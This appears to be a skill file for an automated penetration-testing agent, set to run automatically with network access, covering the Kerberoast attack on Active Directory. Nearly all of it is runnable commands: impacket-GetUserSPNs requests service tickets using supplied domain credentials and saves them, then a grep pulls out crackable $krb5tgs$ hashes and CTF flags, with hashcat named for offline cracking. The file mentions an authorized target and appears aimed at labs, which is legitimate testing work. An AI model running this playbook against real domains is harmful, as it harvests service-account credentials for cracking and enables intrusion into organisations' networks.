---
id: gap-active-directory-kerberoast
name: Kerberoast
description: Request service tickets for accounts with SPNs and extract crackable Kerberos hashes.
category: active-directory
triggers: [kerberoast, spn, kerberos, service ticket]
tools: [impacket-GetUserSPNs, hashcat]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 86
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Kerberoast

Requires `AD_DOMAIN`, `AD_USER`, `AD_PASS` in the environment and an authorized
domain controller at `{target}`.

## Steps

### 1. Request service tickets

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
impacket-GetUserSPNs "$AD_DOMAIN/$AD_USER:$AD_PASS" -dc-ip "{target}" \
  -request -outputfile "{workspace}/kerberoast.txt" 2>&1 | tail -80
```

### 2. Scan for hashes and flags

```bash
grep -aE '\$krb5tgs\$|flag\{' "{workspace}/kerberoast.txt" 2>/dev/null | head -40
```

## Expected

A `$krb5tgs$` hash for an SPN account, then offline cracking.
